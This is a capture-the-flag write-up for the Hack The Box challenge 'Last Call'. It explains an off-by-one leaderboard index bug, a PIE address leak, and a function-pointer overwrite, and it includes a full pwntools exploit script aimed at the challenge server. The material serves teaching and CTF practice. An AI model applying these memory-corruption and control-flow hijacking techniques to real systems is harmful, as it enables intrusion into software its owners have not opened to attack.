# HTB - Last Call (Easy)

**Category:** Reverse Engineering / Pwn
**Architecture:** x86-64
**Binary:** `last_call`
**Target:** `154.57.164.77:32233`

## 1. Challenge Overview

The challenge presents an arcade leaderboard containing 10 slots. The objective is to discover how the cabinet remembers its real champion and trigger the hidden vault function.

The binary contains an out-of-bounds access vulnerability that allows us to overwrite adjacent global data.

## 2. Initial Enumeration

First, inspect the downloaded challenge archive:

```bash
unzip -l challenge.zip
unzip challenge.zip
file last_call
checksec --file=last_call
```

Binary security properties:

- Full RELRO
- Stack Canary
- NX enabled
- PIE enabled
- Debug symbols available
- Not stripped

Run the binary:

```bash
./last_call
```

The application displays four options:

```text
1) Submit a high score
2) View a leaderboard slot
3) Closing time
4) Walk away
```

## 3. Binary Analysis

Identify important functions:

```bash
nm -C last_call | grep -E 'main|cabinet|submit_score|view_slot|closing_time|open_vault_for_real'
```

Important functions:

| Function              | Address (ELF offset) |
| --------------------- | -------------------: |
| `default_jingle`      |             `0x8999` |
| `closing_jingle`      |             `0x89b3` |
| `open_vault_for_real` |             `0x89cd` |
| `submit_score`        |             `0x8c21` |
| `view_slot`           |             `0x8cf6` |
| `closing_time`        |             `0x8de1` |
| `main`                |             `0x8ed5` |

### 3.1 Discovering the Out-of-Bounds Access

Disassemble `view_slot`:

```bash
objdump -d -M intel --disassemble=view_slot last_call
```

The function accepts slot numbers from 0 through 10:

```asm
cmp input, 0
jl invalid_slot

cmp input, 10
jle valid_slot
```

However, the leaderboard contains only 10 legitimate slots: 0–9.

The same boundary condition exists in `submit_score`:

```bash
objdump -d -M intel --disassemble=submit_score last_call
```

It accepts slot 10 and reads exactly 48 raw bytes into the selected slot.

This creates an out-of-bounds read and write vulnerability.

## 4. Understanding the Global Memory Layout

Inspect the global variable:

```bash
nm -CS last_call | grep cabinet
```

Output:

```text
00000000000d31e0 0000000000000230 b cabinet
```

Each leaderboard entry occupies `0x30` (48) bytes.

Ten entries occupy:

```text
10 * 0x30 = 0x1e0
```

Therefore, slot 10 begins at:

```text
cabinet + 0x1e0
```

The adjacent memory contains important state:

| Offset   | Purpose                 |
| -------- | ----------------------- |
| `+0x1e0` | Closing-time trigger    |
| `+0x1e8` | Function pointer        |
| `+0x1f0` | Adjacent cleared memory |

## 5. Finding the Hidden Function

Inspect the hidden function:

```bash
objdump -d -M intel --disassemble=open_vault_for_real last_call
```

The function opens `flag.txt`, reads its contents and prints them.

Now inspect `closing_time`:

```bash
objdump -d -M intel --disassemble=closing_time last_call
```

Its logic is effectively:

```c
if (*(int *)(cabinet + 0x1e0) != 0) {
    function_pointer = *(void **)(cabinet + 0x1e8);
    function_pointer();
} else {
    closing_jingle();
}
```

This means we can overwrite the trigger and function pointer using slot 10.

## 6. PIE Address Leak

Since PIE is enabled, static function offsets cannot directly be used as runtime addresses.

Fortunately, viewing slot 10 exposes the adjacent function pointer.

Run:

```bash
printf '2\n10\n4\n' | ./last_call
```

Example output:

```text
[slot 10] raw dump (48 bytes):
00 00 00 00 00 00 00 00 b3 79 45 88 76 75 00 00
```

The eight bytes:

```text
b3 79 45 88 76 75 00 00
```

represent the little-endian runtime address of `closing_jingle`.

Convert it using:

```python
closing = u64(data[8:16])
```

Known ELF offsets:

```text
closing_jingle       = 0x89b3
open_vault_for_real  = 0x89cd
```

Calculate the target runtime address:

```python
open_vault = closing + 0x1a
```

Because:

```text
0x89cd - 0x89b3 = 0x1a
```

## 7. Exploitation

The payload overwrites the adjacent global state.

Memory layout of the 48-byte payload:

| Offset |     Size | Data                                     |
| ------ | -------: | ---------------------------------------- |
| `0x00` |  4 bytes | `AAAA` — non-zero trigger                |
| `0x04` |  4 bytes | `BBBB`                                   |
| `0x08` |  8 bytes | Runtime address of `open_vault_for_real` |
| `0x10` | 16 bytes | Padding                                  |
| `0x20` |  4 bytes | Padding                                  |
| `0x24` | 12 bytes | Padding                                  |

### 7.1 Complete Remote Exploit

Save the following script as `exploit.py`:

```python
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

HOST = '154.57.164.77'
PORT = 32233

p = remote(HOST, PORT)

try:
    # Step 1: Leak closing_jingle pointer
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'slot (0-9): ', b'10')
    p.recvuntil(b'[slot 10] raw dump (48 bytes):\n')

    data = bytes.fromhex(p.recvline().decode().strip())

    closing_jingle = u64(data[8:16])
    open_vault = closing_jingle + 0x1a

    log.success(f"closing_jingle: {hex(closing_jingle)}")
    log.success(f"open_vault_for_real: {hex(open_vault)}")

    # Step 2: Construct 48-byte payload
    payload  = b'AAAA'
    payload += b'BBBB'
    payload += p64(open_vault)
    payload  = payload.ljust(32, b'C')
    payload += b'D' * 4
    payload += b'E' * 12

    assert len(payload) == 48

    # Step 3: Overwrite slot 10
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'slot (0-9): ', b'10')
    p.recvuntil(b'jingle_ptr[8]):')
    p.send(payload)

    # Step 4: Trigger hidden function
    p.sendlineafter(b'> ', b'3')

    # Step 5: Receive flag
    p.interactive()

except EOFError:
    log.failure("Connection closed unexpectedly")

finally:
    p.close()
```

Run:

```bash
python3 exploit.py
```

## 8. Exploitation Result

The local testing binary returned:

```text
[cabinet] something ancient grinds, and the real vault finally gives way...

HTB{f4k3_fl4g_4_t3st1ng}
```

This was the local testing flag.

The same exploit was then executed against the remote HTB instance, successfully retrieving the actual challenge flag.

## 9. Root Cause

The vulnerability comes from an incorrect boundary check.

The program accepts slot 10 even though only slots 0–9 are legitimate leaderboard entries.

Because the program calculates the memory address using:

```c
cabinet + slot * 0x30
```

selecting slot 10 allows access to adjacent global state.

The vulnerability becomes exploitable because the same out-of-bounds area contains both a trigger variable and an indirect function pointer.

## 10. Key Takeaways

- Incorrect array boundary validation can cause out-of-bounds memory access.
- Global variables located next to arrays can become vulnerable.
- Information disclosure can defeat PIE address randomization.
- Function pointers can create powerful control-flow hijacking opportunities.
- Reverse engineering with `nm`, `objdump`, and `checksec` helps identify hidden functionality.

**Challenge completed successfully.**
